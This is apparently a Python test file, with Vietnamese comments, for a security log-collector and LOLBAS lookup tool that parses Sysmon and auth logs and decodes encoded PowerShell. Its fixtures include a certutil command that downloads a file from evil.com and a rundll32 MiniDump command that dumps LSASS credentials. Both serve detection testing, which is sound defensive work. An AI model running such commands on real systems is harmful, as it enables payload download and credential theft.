import os
import json
import tempfile
import importlib.util
import pytest

# Nạp module collect_logs từ thư mục skills/log-collector/
script_path = os.path.normpath(os.path.join(os.path.dirname(__file__), "..", "skills", "log-collector", "collect_logs.py"))
spec = importlib.util.spec_from_file_location("collect_logs", script_path)
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

collect_logs = mod.collect_logs
decode_powershell = mod.decode_powershell

def test_decode_powershell():
    """Kiểm tra giải mã PowerShell Base64 EncodedCommand dạng UTF-16LE."""
    # Lệnh: whoami
    # Base64 UTF-16LE của 'whoami' là 'dwBoAG8AYQBtAGkA'
    cmd = "powershell.exe -enc dwBoAG8AYQBtAGkA"
    decoded = decode_powershell(cmd)
    assert decoded == "whoami"

def test_collect_logs_wazuh_mordor_standard_json():
    """Kiểm tra collect_logs trên Standard JSON Array của Wazuh Mordor Sysmon."""
    sample_records = [
        {
            "timestamp": "2026-10-27T10:00:00Z",
            "agent": {"ip": "192.168.250.70", "name": "windows-workstation"},
            "rule": {"id": "08001", "level": 6},
            "data": {
                "win": {
                    "system": {"eventID": 1},
                    "eventdata": {
                        "UtcTime": "2026-10-27 10:00:00.000",
                        "Image": "C:\\Windows\\System32\\cmd.exe",
                        "CommandLine": "cmd.exe /c powershell -enc dwBoAG8AYQBtAGkA",
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "Hashes": "MD5=2A5F8E9C7D4B3A1F0E8C7D6B5A4F3E2D"
                    }
                }
            }
        },
        {
            "timestamp": "2026-10-27T10:02:00Z",
            "agent": {"ip": "192.168.250.70"},
            "rule": {"id": "08003", "level": 5},
            "data": {
                "win": {
                    "system": {"eventID": 3},
                    "eventdata": {
                        "UtcTime": "2026-10-27 10:02:00.000",
                        "Image": "C:\\Windows\\System32\\cmd.exe",
                        "DestinationIp": "40.80.148.42",
                        "DestinationPort": 443
                    }
                }
            }
        }
    ]

    with tempfile.TemporaryDirectory() as tmpdir:
        input_file = os.path.join(tmpdir, "mordor_test.json")
        with open(input_file, "w", encoding="utf-8") as f:
            json.dump(sample_records, f, indent=2)

        res = collect_logs(
            dest_ip="192.168.250.70",
            target_timestamp="2026-10-27T10:00:00Z",
            window_minutes=10,
            input_file=input_file
        )

        assert "error" not in res
        assert len(res["suspicious_processes"]) == 1
        proc = res["suspicious_processes"][0]
        assert "cmd.exe" in proc["image"].lower()
        assert proc["decoded_command"] == "whoami"
        assert "40.80.148.42" in res["unique_external_ips"]

def test_collect_logs_linux_auth_failed():
    """Kiểm tra collect_logs bóc tách sự kiện Linux Auth failed logins theo triết lý Zero-Hardcode."""
    sample_records = [
        {
            "timestamp": "2026-10-27T11:43:05Z",
            "agent": {"ip": "192.168.1.10", "name": "linux-server"},
            "rule": {"id": "5710", "level": 5, "description": "Failed password"},
            "data": {
                "srcip": "173.234.31.186",
                "srcuser": "root",
                "srcport": 51234
            }
        }
    ]
    with tempfile.TemporaryDirectory() as tmpdir:
        input_file = os.path.join(tmpdir, "linux_test.json")
        with open(input_file, "w", encoding="utf-8") as f:
            json.dump(sample_records, f, indent=2)

        res = collect_logs(
            dest_ip="192.168.1.10",
            target_timestamp="2026-10-27T11:43:05Z",
            window_minutes=10,
            input_file=input_file
        )

        assert "error" not in res
        assert len(res.get("auth_anomalies", [])) == 1
        assert res["auth_anomalies"][0]["user"] == "root"
        assert res["auth_anomalies"][0]["src_ip"] == "173.234.31.186"

def test_lolbas_provider_rich_context():
    """Kiểm thử LolbasProvider nạp tri thức chuẩn và bóc tách siêu dữ liệu phong phú (Category, MitreID, Usecase)."""
    from orchestrator.lolbas_provider import LolbasProvider
    provider = LolbasProvider()
    
    # 1. Tra cứu Certutil.exe
    info = provider.lookup("C:\\Windows\\System32\\certutil.exe", "certutil.exe -urlcache -split -f http://evil.com/mal.exe")
    assert info is not None
    assert info["is_lolbin"] is True
    assert "Download" in info["categories"]
    assert "T1105" in info["mitre_ids"]
    assert len(info["usecases"]) > 0
    assert "hypothesis" in info
    assert "Certutil.exe" in info["hypothesis"]

    # 2. Tra cứu Rundll32.exe
    info_run = provider.lookup("rundll32.exe", "rundll32.exe comsvcs.dll, MiniDump 624 lsass.dmp full")
    assert info_run is not None
    assert info_run["is_lolbin"] is True
    assert any("Dump" in cat or "Execute" in cat for cat in info_run["categories"])
